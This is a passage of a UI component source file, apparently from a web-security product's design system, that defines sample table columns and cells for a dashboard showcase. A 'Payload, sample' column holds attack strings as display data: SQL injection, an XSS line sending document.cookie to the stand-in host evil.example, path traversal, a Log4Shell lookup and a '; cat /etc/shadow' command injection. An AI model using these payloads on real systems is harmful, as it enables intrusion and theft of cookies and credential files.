            <AvatarName>Sara Lind</AvatarName>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm'>
          <AvatarFallback name='Omar Haddad' />
          <AvatarContent>
            <AvatarName>Omar Haddad</AvatarName>
          </AvatarContent>
        </Avatar>,
      ),
    },
    {
      id: 'user-email',
      name: 'Person with email',
      component: "Avatar size='sm' + AvatarDescription",
      width: [220, 280, 420],
      growth: 'grow',
      cells: values(
        <Avatar size='sm' className='items-start'>
          <AvatarImage src={PHOTO} />
          <AvatarFallback name='Alex Morgan' />
          <AvatarContent>
            <AvatarName>Alex Morgan</AvatarName>
            <AvatarDescription>alex.morgan@example.com</AvatarDescription>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm' className='items-start'>
          <AvatarFallback name='Maximilian Alexander von Hohenberg-Schwarzenfeld' />
          <AvatarContent>
            <AvatarName>Maximilian Alexander von Hohenberg-Schwarzenfeld</AvatarName>
            <AvatarDescription>
              maximilian.von.hohenberg-schwarzenfeld@example.com
            </AvatarDescription>
          </AvatarContent>
        </Avatar>,
        SINGLE,
        ALWAYS,
        <Avatar size='sm' className='items-start'>
          <AvatarFallback name='Dev Patel' />
          <AvatarContent>
            <AvatarName>Dev Patel</AvatarName>
            <AvatarDescription>dev@example.com</AvatarDescription>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm' className='items-start'>
          <AvatarFallback name='Sara Lind' />
          <AvatarContent>
            <AvatarName>Sara Lind</AvatarName>
            <AvatarDescription>sara.lind@example.com</AvatarDescription>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm' className='items-start'>
          <AvatarFallback name='Omar Haddad' />
          <AvatarContent>
            <AvatarName>Omar Haddad</AvatarName>
            <AvatarDescription>omar@example.com</AvatarDescription>
          </AvatarContent>
        </Avatar>,
      ),
    },
    {
      id: 'integration',
      name: 'Integration, channel',
      component: 'Icon + Text over Text',
      width: [220, 300, 440],
      growth: 'grow',
      cells: values(
        <HStack gap={12} align='center'>
          <Slack size='xl' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              Security alerts
            </Text>
            <Text size='xs' color='secondary' truncate>
              Slack · #sec-alerts
            </Text>
          </VStack>
        </HStack>,
        <HStack gap={12} align='center'>
          <Slack size='xl' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              Production incidents of the payments gateway in the EU region
            </Text>
            <Text size='xs' color='secondary' truncate>
              Slack · #payments-gateway-eu-production-incidents
            </Text>
          </VStack>
        </HStack>,
        SINGLE,
        ALWAYS,
        <HStack gap={12} align='center'>
          <Google size='xl' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              Google UXD staff
            </Text>
            <Text size='xs' color='secondary' truncate>
              Google Workspace
            </Text>
          </VStack>
        </HStack>,
        <HStack gap={12} align='center'>
          <Microsoft size='xl' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              New UXD
            </Text>
            <Text size='xs' color='secondary' truncate>
              Microsoft Entra ID
            </Text>
          </VStack>
        </HStack>,
        <HStack gap={12} align='center'>
          <Github size='xl' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              Release notes
            </Text>
            <Text size='xs' color='secondary' truncate>
              GitHub · wallarm/design-system
            </Text>
          </VStack>
        </HStack>,
      ),
    },
    {
      id: 'order',
      name: 'Order number',
      component: 'Text',
      width: [64, 64, 64],
      growth: 'fixed',
      cells: values(
        <Text size='sm' color='secondary'>
          1
        </Text>,
        <Text size='sm' color='secondary'>
          128
        </Text>,
        SINGLE,
        ALWAYS,
        <Text size='sm' color='secondary'>
          2
        </Text>,
        <Text size='sm' color='secondary'>
          3
        </Text>,
        <Text size='sm' color='secondary'>
          4
        </Text>,
      ),
    },
    // People
    {
      id: 'email',
      name: 'Email',
      component: 'Text',
      width: [180, 240, 320],
      growth: 'content',
      cells: values(
        <Text size='sm' truncate>
          anna.miller@example.com
        </Text>,
        <Text size='sm' truncate>
          maximilian.von.hohenberg@subsidiary.example-holding.com
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' truncate>
          dev@example.com
        </Text>,
        <Text size='sm' truncate>
          sara.lind@example.com
        </Text>,
        <Text size='sm' truncate>
          ci@example.com
        </Text>,
      ),
    },
    {
      id: 'actor',
      name: 'Created by, actor',
      component: "Avatar size='sm'",
      width: [140, 180, 240],
      growth: 'content',
      cells: values(
        <Avatar size='sm'>
          <AvatarImage src={PHOTO} />
          <AvatarFallback name='Alex Morgan' />
          <AvatarContent>
            <AvatarName>Alex Morgan</AvatarName>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm'>
          <AvatarFallback name='Maximilian von Hohenberg' />
          <AvatarContent>
            <AvatarName>Maximilian von Hohenberg</AvatarName>
          </AvatarContent>
        </Avatar>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Avatar size='sm'>
          <AvatarFallback name='Dev Patel' />
          <AvatarContent>
            <AvatarName>Dev Patel</AvatarName>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm'>
          <AvatarFallback name='Sara Lind' />
          <AvatarContent>
            <AvatarName>Sara Lind</AvatarName>
          </AvatarContent>
        </Avatar>,
        <Text size='sm' color='secondary'>
          System
        </Text>,
      ),
    },
    {
      id: 'roles',
      name: 'Roles',
      component: 'OverflowList of Tag',
      width: [200, 256, 340],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Admin']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Read-only security analyst']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Admin', 'Analyst', 'Deploy', 'Billing', 'Viewer']}
          itemRenderer={renderTag}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Analyst']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Deploy', 'Billing']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Global admin']}
          itemRenderer={renderTag}
        />,
      ),
    },
    {
      id: 'groups',
      name: 'Groups',
      component: 'OverflowList of Tag',
      width: [200, 256, 340],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Security team']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Platform reliability engineering']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Security team', 'SRE', 'Support', 'EU', 'Contractors', 'Everyone', 'On-call']}
          itemRenderer={renderTag}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Contractors']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Support', 'EU']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Everyone']}
          itemRenderer={renderTag}
        />,
      ),
    },
    {
      id: 'provider',
      name: 'Provider, service',
      component: 'Icon + Text',
      width: [140, 180, 240],
      growth: 'content',
      cells: values(
        <HStack gap={8} align='center'>
          <Slack size='md' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              Slack
            </Text>
          </VStack>
        </HStack>,
        <HStack gap={8} align='center'>
          <Microsoft size='md' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              Microsoft Entra ID
            </Text>
          </VStack>
        </HStack>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <HStack gap={8} align='center'>
          <Google size='md' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              Google
            </Text>
          </VStack>
        </HStack>,
        <HStack gap={8} align='center'>
          <Github size='md' className='shrink-0' />
          <VStack gap={2} align='stretch' className='min-w-0'>
            <Text size='sm' truncate>
              GitHub
            </Text>
          </VStack>
        </HStack>,
        <Text size='sm' truncate>
          Password
        </Text>,
      ),
    },
    // Network
    {
      id: 'ip',
      name: 'IP address',
      component: 'Ip + IpCountry + IpAddress',
      width: [120, 168, 220],
      growth: 'content',
      cells: values(
        <Ip>
          <IpCountry code='US' />
          <IpAddress>203.0.113.7</IpAddress>
        </Ip>,
        <Ip>
          <IpCountry code='JP' />
          <IpAddress>2001:db8:85a3::8a2e:370:7334</IpAddress>
        </Ip>,
        <OverflowList
          className='gap-8'
          items={['203.0.113.7', '198.51.100.24', '192.0.2.55', '203.0.113.201']}
          itemRenderer={renderAddress}
          overflowRenderer={renderMore}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Ip>
          <IpCountry code='DE' />
          <IpAddress>198.51.100.24</IpAddress>
        </Ip>,
        <Ip>
          <IpAddress>10.0.4.12</IpAddress>
        </Ip>,
        <Ip>
          <IpAddress>198.51.100.0/24</IpAddress>
        </Ip>,
      ),
    },
    {
      id: 'ip-provider',
      name: 'IP with provider',
      component: 'Ip + IpProvider',
      width: [160, 220, 300],
      growth: 'content',
      cells: values(
        <Ip>
          <IpCountry code='US' />
          <IpAddress>203.0.113.7</IpAddress>
          <IpProvider>AWS</IpProvider>
        </Ip>,
        <Ip>
          <IpCountry code='JP' />
          <IpAddress>2001:db8:85a3::8a2e:370:7334</IpAddress>
          <IpProvider>Azure</IpProvider>
        </Ip>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Ip>
          <IpCountry code='DE' />
          <IpAddress>198.51.100.24</IpAddress>
          <IpProvider>GCP</IpProvider>
        </Ip>,
        <Ip>
          <IpCountry code='NL' />
          <IpAddress>192.0.2.55</IpAddress>
          <IpProvider>VPN</IpProvider>
        </Ip>,
        <Ip>
          <IpCountry code='BR' />
          <IpAddress>203.0.113.201</IpAddress>
          <IpProvider>Tor</IpProvider>
        </Ip>,
      ),
    },
    {
      id: 'ip-port',
      name: 'IP with port',
      component: 'Ip + IpPort',
      width: [150, 200, 270],
      growth: 'content',
      cells: values(
        <Ip>
          <IpCountry code='US' />
          <IpAddress>203.0.113.7</IpAddress>
          <IpPort>:443</IpPort>
        </Ip>,
        <Ip>
          <IpCountry code='JP' />
          <IpAddress>2001:db8::7334</IpAddress>
          <IpPort>:8443</IpPort>
        </Ip>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Ip>
          <IpCountry code='DE' />
          <IpAddress>198.51.100.24</IpAddress>
          <IpPort>:80</IpPort>
        </Ip>,
        <Ip>
          <IpAddress>10.0.4.12</IpAddress>
          <IpPort>:5432</IpPort>
        </Ip>,
        <Ip>
          <IpCountry code='NL' />
          <IpAddress>192.0.2.55</IpAddress>
          <IpPort>:22</IpPort>
        </Ip>,
      ),
    },
    {
      id: 'host',
      name: 'Host, domain',
      component: "Code size='m'",
      width: [160, 240, 320],
      growth: 'content',
      cells: values(
        <Code size='m' truncate>
          api.example.com
        </Code>,
        <Code size='m' truncate>
          payments-gateway.checkout.eu-west-1.internal.example.com
        </Code>,
        <OverflowList
          className='gap-8'
          items={['api.example.com', 'shop.example.com', 'admin.example.com', 'cdn.example.com']}
          itemRenderer={renderHost}
          overflowRenderer={renderMore}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Code size='m' truncate>
          shop.example.com
        </Code>,
        <Code size='m' truncate>
          localhost:8080
        </Code>,
        <Code size='m' truncate>
          *.example.com
        </Code>,
      ),
    },
    {
      id: 'path',
      name: 'Path, URI',
      component: "Code size='m'",
      width: [200, 280, 380],
      growth: 'content',
      cells: values(
        <Code size='m' truncate>
          /api/v2/orders/8812
        </Code>,
        <Code size='m' truncate>
          /api/v2/customers/5521/payment-methods/9917/verify?source=mobile
        </Code>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Code size='m' truncate>
          /
        </Code>,
        <Code size='m' truncate>
          /login
        </Code>,
        <Code size='m' truncate>
          /graphql
        </Code>,
      ),
    },
    {
      id: 'method',
      name: 'HTTP method',
      component: 'HttpMethod',
      width: [96, 96, 96],
      growth: 'fixed',
      cells: values(
        <HttpMethod method='GET' />,
        <HttpMethod method='OPTIONS' />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <HttpMethod method='POST' />,
        <HttpMethod method='PUT' />,
        <HttpMethod method='DELETE' />,
      ),
    },
    {
      id: 'response-code',
      name: 'Response code',
      component: 'ResponseCode',
      width: [96, 96, 96],
      growth: 'fixed',
      cells: values(
        <ResponseCode code={200} />,
        <ResponseCode code={204} />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <ResponseCode code={301} />,
        <ResponseCode code={404} />,
        <ResponseCode code={500} />,
      ),
    },
    {
      id: 'protocol',
      name: 'Protocol',
      component: 'Tag',
      width: [96, 96, 96],
      growth: 'fixed',
      cells: values(
        <Tag>REST</Tag>,
        <Tag>GraphQL</Tag>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Tag>gRPC</Tag>,
        <Tag>MCP</Tag>,
        <Tag>SOAP</Tag>,
      ),
    },
    {
      id: 'parameter',
      name: 'Request parameter',
      component: 'ParameterPath',
      width: [180, 240, 320],
      growth: 'content',
      cells: values(
        <ParameterPath method='POST' segments={['body', 'email']} />,
        <ParameterPath method='POST' segments={['body', 'user', 'addresses', '0', 'street']} />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <ParameterPath method='GET' segments={['query', 'id']} />,
        <ParameterPath segments={['header', 'Cookie']} />,
        <ParameterPath segments={['path', '2']} />,
      ),
    },
    {
      id: 'payload',
      name: 'Payload, sample',
      component: 'InlineCodeSnippet',
      width: [200, 280, 380],
      growth: 'content',
      cells: values(
        <InlineCodeSnippet
          code="' OR 1=1 --"
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='<script>fetch("https://evil.example/c?"+document.cookie)</script>'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <InlineCodeSnippet
          code='../../etc/passwd'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='${jndi:ldap://x}'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='; cat /etc/shadow'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
      ),
    },
    {
      id: 'user-agent',
      name: 'User agent',
      component: "Code size='m'",
      width: [180, 240, 320],
      growth: 'content',
      cells: values(
        <Code size='m' truncate>
          curl/8.4.0
        </Code>,
        <Code size='m' truncate>
          Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15
        </Code>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Code size='m' truncate>
          python-requests/2.31
        </Code>,
        <Code size='m' truncate>
          sqlmap/1.7
        </Code>,
        <Code size='m' truncate>
          Go-http-client/2.0
        </Code>,
      ),
    },
    {
      id: 'authentication',
      name: 'Authentication',
      component: 'Tag',
      width: [100, 140, 180],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Bearer']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['OAuth 2.0']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Bearer', 'API key', 'Basic']}
          itemRenderer={renderTag}
        />,
        <Text size='sm' color='secondary'>
          None
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['API key']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Basic']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['mTLS']}
          itemRenderer={renderTag}
        />,
      ),
    },
    {
      id: 'country',
      name: 'Country',
      component: 'Country',
      width: [120, 160, 220],
      growth: 'content',
      cells: values(
        <Country code='NL'>
          <CountryFlag />
          <CountryName />
        </Country>,
        <Country code='AE'>
          <CountryFlag />
          <CountryName />
        </Country>,
        <OverflowList
          className='gap-8'
          items={['NL', 'DE', 'BR', 'JP'] as const}
          itemRenderer={renderCountry}
          overflowRenderer={renderMore}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Country code='DE'>
          <CountryFlag />
          <CountryName />
        </Country>,
        <Country code='BR'>
          <CountryFlag />
          <CountryName />
        </Country>,
        <Country code='JP'>
          <CountryFlag />
          <CountryName />
        </Country>,
      ),
    },
    // Identifiers
    {
      id: 'id',
      name: 'ID',
      component: 'InlineCodeSnippet',
      width: [140, 200, 280],
      growth: 'content',
      cells: values(
        <InlineCodeSnippet
          code='log-demo'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='4bc509c6-a7f7-4f4e-800a-2f61c0d1e9b7'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <InlineCodeSnippet
          code='acl_77b0e2'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='dep_8f2a91c41'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='rule-42'
          size='sm'
          className='inline-block max-w-full truncate align-middle'
        />,
      ),
    },
    {
      id: 'code-value',
      name: 'Code value',
      component: 'InlineCodeSnippet copyable={false}',
      width: [130, 180, 240],
      growth: 'content',
      cells: values(
        <InlineCodeSnippet
          code='application/json'
          size='sm'
          copyable={false}
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='Content-Security-Policy-Report-Only'
          size='sm'
          copyable={false}
          className='inline-block max-w-full truncate align-middle'
        />,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <InlineCodeSnippet
          code='eu-west-1'
          size='sm'
          copyable={false}
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='v2'
          size='sm'
          copyable={false}
          className='inline-block max-w-full truncate align-middle'
        />,
        <InlineCodeSnippet
          code='true'
          size='sm'
          copyable={false}
          className='inline-block max-w-full truncate align-middle'
        />,
      ),
    },
    {
      id: 'secret',
      name: 'Secret, token',
      component: "Code size='m'",
      width: [140, 180, 240],
      growth: 'content',
      cells: values(
        <Code size='m' truncate>
          wlrm_••••4f2a
        </Code>,
        <Code size='m' truncate>
          wlrm_live_••••••••9Q4K
        </Code>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Code size='m' truncate>
          sk-••••TyTs
        </Code>,
        <Code size='m' truncate>
          ••••••••
        </Code>,
        <Code size='m' truncate>
          pk_••••h3uR
        </Code>,
      ),
    },
    {
      id: 'cve',
      name: 'CVE',
      component: 'Tag + Bug',
      width: [130, 170, 230],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CVE-2024-3094']}
          itemRenderer={renderCve}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CVE-2021-44228']}
          itemRenderer={renderCve}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CVE-2024-3094', 'CVE-2023-4863', 'CVE-2014-0160']}
          itemRenderer={renderCve}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CVE-2023-4863']}
          itemRenderer={renderCve}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CVE-2014-0160']}
          itemRenderer={renderCve}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CVE-2017-5638']}
          itemRenderer={renderCve}
        />,
      ),
    },
    {
      id: 'cwe',
      name: 'CWE, OWASP',
      component: 'Tag',
      width: [120, 160, 220],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CWE-89']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CWE-1321']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CWE-89', 'CWE-79', 'CWE-22', 'CWE-352']}
          itemRenderer={renderTag}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['API1:2023']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['A03:2021']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['CWE-79']}
          itemRenderer={renderTag}
        />,
      ),
    },
    {
      id: 'ticket',
      name: 'Ticket',
      component: 'Link',
      width: [100, 140, 190],
      growth: 'content',
      cells: values(
        <Link size='md' href='#ticket' className='block truncate'>
          WDS-212
        </Link>,
        <Link size='md' href='#ticket' className='block truncate'>
          PLATFORM-10482
        </Link>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Link size='md' href='#ticket' className='block truncate'>
          INC-12
        </Link>,
        <Link size='md' href='#ticket' className='block truncate'>
          SEC-7
        </Link>,
        <Link size='md' href='#ticket' className='block truncate'>
          DESIGN-340
        </Link>,
      ),
    },
    {
      id: 'version',
      name: 'Version',
      component: "Code size='m'",
      width: [96, 96, 130],
      growth: 'content',
      cells: values(
        <Code size='m' truncate>
          5.5.0
        </Code>,
        <Code size='m' truncate>
          6.0.0-rc.12
        </Code>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Code size='m' truncate>
          4.10.2
        </Code>,
        <Code size='m' truncate>
          latest
        </Code>,
        <Code size='m' truncate>
          0.9
        </Code>,
      ),
    },
    // Classification
    {
      id: 'status',
      name: 'Status',
      component: "Badge variant='dotted' type='secondary'",
      width: [140, 140, 140],
      growth: 'fixed',
      cells: values(
        <Badge variant='dotted' type='secondary' color='red'>
          Blocked
        </Badge>,
        <Badge type='secondary' color='yellow'>
          <TriangleAlert />
          Needs attention
        </Badge>,
        SINGLE,
        ALWAYS,
        <Badge variant='dotted' type='secondary' color='green'>
          Active
        </Badge>,
        <Badge variant='dotted' type='secondary' color='blue'>
          In progress
        </Badge>,
        <Badge variant='dotted' type='secondary' color='gray'>
          Deactivated
        </Badge>,
      ),
    },
    {
      id: 'severity',
      name: 'Severity, risk',
      component: 'Badge',
      width: [110, 110, 110],
      growth: 'fixed',
      cells: values(
        <Badge color='w-orange'>High</Badge>,
        <Badge color='red'>Critical</Badge>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Badge color='red'>Critical</Badge>,
        <Badge color='yellow'>Medium</Badge>,
        <Badge color='slate'>Low</Badge>,
      ),
    },
    {
      id: 'risk-score',
      name: 'Risk score',
      component: 'Badge + Text',
      width: [130, 130, 130],
      growth: 'fixed',
      cells: values(
        <HStack gap={8}>
          <Badge color='w-orange'>High</Badge>
          <Text size='sm'>7.5</Text>
        </HStack>,
        <HStack gap={8}>
          <Badge color='red'>Critical</Badge>
          <Text size='sm'>10.0</Text>
        </HStack>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <HStack gap={8}>
          <Badge color='red'>Critical</Badge>
          <Text size='sm'>9.8</Text>
        </HStack>,
        <HStack gap={8}>
          <Badge color='yellow'>Medium</Badge>
          <Text size='sm'>5.0</Text>
        </HStack>,
        <HStack gap={8}>
          <Badge color='slate'>Low</Badge>
          <Text size='sm'>1.0</Text>
        </HStack>,
      ),
    },
    {
      id: 'attack-type',
      name: 'Attack type, category',
      component: 'OverflowList of Tag',
      width: [130, 180, 240],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['SQLi']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Server-side template injection']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['SQLi', 'XSS', 'RCE', 'Path traversal']}
          itemRenderer={renderTag}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Path traversal']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Brute force']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['BOLA']}
          itemRenderer={renderTag}
        />,
      ),
    },
    {
      id: 'list-type',
      name: 'List type',
      component: "Badge variant='dotted' type='text'",
      width: [120, 120, 120],
      growth: 'fixed',
      cells: values(
        <Badge variant='dotted' type='text' color='red'>
          Block list
        </Badge>,
        <Badge variant='dotted' type='text' color='green'>
          Allow list
        </Badge>,
        SINGLE,
        ALWAYS,
        <Badge variant='dotted' type='text' color='red'>
          Block list
        </Badge>,
        <Badge variant='dotted' type='text' color='green'>
          Allow list
        </Badge>,
        <Badge variant='dotted' type='text' color='red'>
          Block list
        </Badge>,
      ),
    },
    {
      id: 'scope',
      name: 'Scope',
      component: "Badge variant='dotted' type='text'",
      width: [120, 150, 200],
      growth: 'content',
      cells: values(
        <HStack gap={4}>
          <Badge variant='dotted' type='text' color='violet'>
            Organization
          </Badge>
        </HStack>,
        <HStack gap={4}>
          <Badge variant='dotted' type='text' color='blue'>
            payments-gateway-eu-west-1
          </Badge>
        </HStack>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <HStack gap={4}>
          <Badge variant='dotted' type='text' color='blue'>
            checkout-prod
          </Badge>
        </HStack>,
        <HStack gap={4}>
          <Lock size='sm' className='text-icon-secondary' />
          <Badge variant='dotted' type='text' color='violet'>
            Organization
          </Badge>
        </HStack>,
        <HStack gap={4}>
          <Badge variant='dotted' type='text' color='violet'>
            Global
          </Badge>
        </HStack>,
      ),
    },
    {
      id: 'type',
      name: 'Type (plain)',
      component: 'Text',
      width: [80, 120, 160],
      growth: 'content',
      cells: values(
        <Text size='sm' truncate>
          Lua
        </Text>,
        <Text size='sm' truncate>
          WAAP Connector
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' truncate>
          Inline WAAP
        </Text>,
        <Text size='sm' truncate>
          Splunk HEC
        </Text>,
        <Text size='sm' truncate>
          Webhook
        </Text>,
      ),
    },
    {
      id: 'role-type',
      name: 'Role type',
      component: 'Tag',
      width: [120, 120, 120],
      growth: 'fixed',
      cells: values(
        <Tag>Predefined</Tag>,
        <Tag>Predefined</Tag>,
        SINGLE,
        ALWAYS,
        <Tag>Managed</Tag>,
        <Tag>Custom</Tag>,
        <Tag>Custom</Tag>,
      ),
    },
    {
      id: 'source',
      name: 'Owner, source',
      component: 'Text',
      width: [100, 140, 180],
      growth: 'content',
      cells: values(
        <Text size='sm' truncate>
          Wallarm managed
        </Text>,
        <Text size='sm' truncate>
          Passive Detection
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' truncate>
          Custom
        </Text>,
        <Text size='sm' truncate>
          Predefined
        </Text>,
        <Text size='sm' truncate>
          Active scan
        </Text>,
      ),
    },
    {
      id: 'summary',
      name: 'Composition summary',
      component: 'Text, details in secondary',
      width: [160, 220, 300],
      growth: 'content',
      cells: values(
        <Text size='sm' truncate>
          Mixed <span className='text-text-secondary'>· 1 IP range, 1 IP list</span>
        </Text>,
        <Text size='sm' truncate>
          Mixed <span className='text-text-secondary'>· 12 IP ranges, 3 IP lists, 2 countries</span>
        </Text>,
        SINGLE,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <Text size='sm' truncate>
          IP <span className='text-text-secondary'>· 4 IP ranges</span>
        </Text>,
        <Text size='sm' truncate>
          Deployments <span className='text-text-secondary'>· 7</span>
        </Text>,
        <Text size='sm' truncate>
          Group <span className='text-text-secondary'>· Infrastructure Admins</span>
        </Text>,
      ),
    },
    {
      id: 'sensitive-data',
      name: 'Sensitive data',
      component: 'OverflowList of Tag',
      width: [140, 180, 240],
      growth: 'content',
      cells: values(
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Email']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Payment card number']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Email', 'Phone', 'Token', 'SSN', 'Password', 'Address']}
          itemRenderer={renderTag}
        />,
        <Text size='sm' color='secondary'>
          —
        </Text>,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Token']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['SSN']}
          itemRenderer={renderTag}
        />,
        <OverflowList
          className='gap-4'
          overflowRenderer={renderMore}
          items={['Password']}
          itemRenderer={renderTag}
        />,
      ),
    },
    {
      id: 'tags',
      name: 'Tags, labels',
      component: 'OverflowList of Tag',
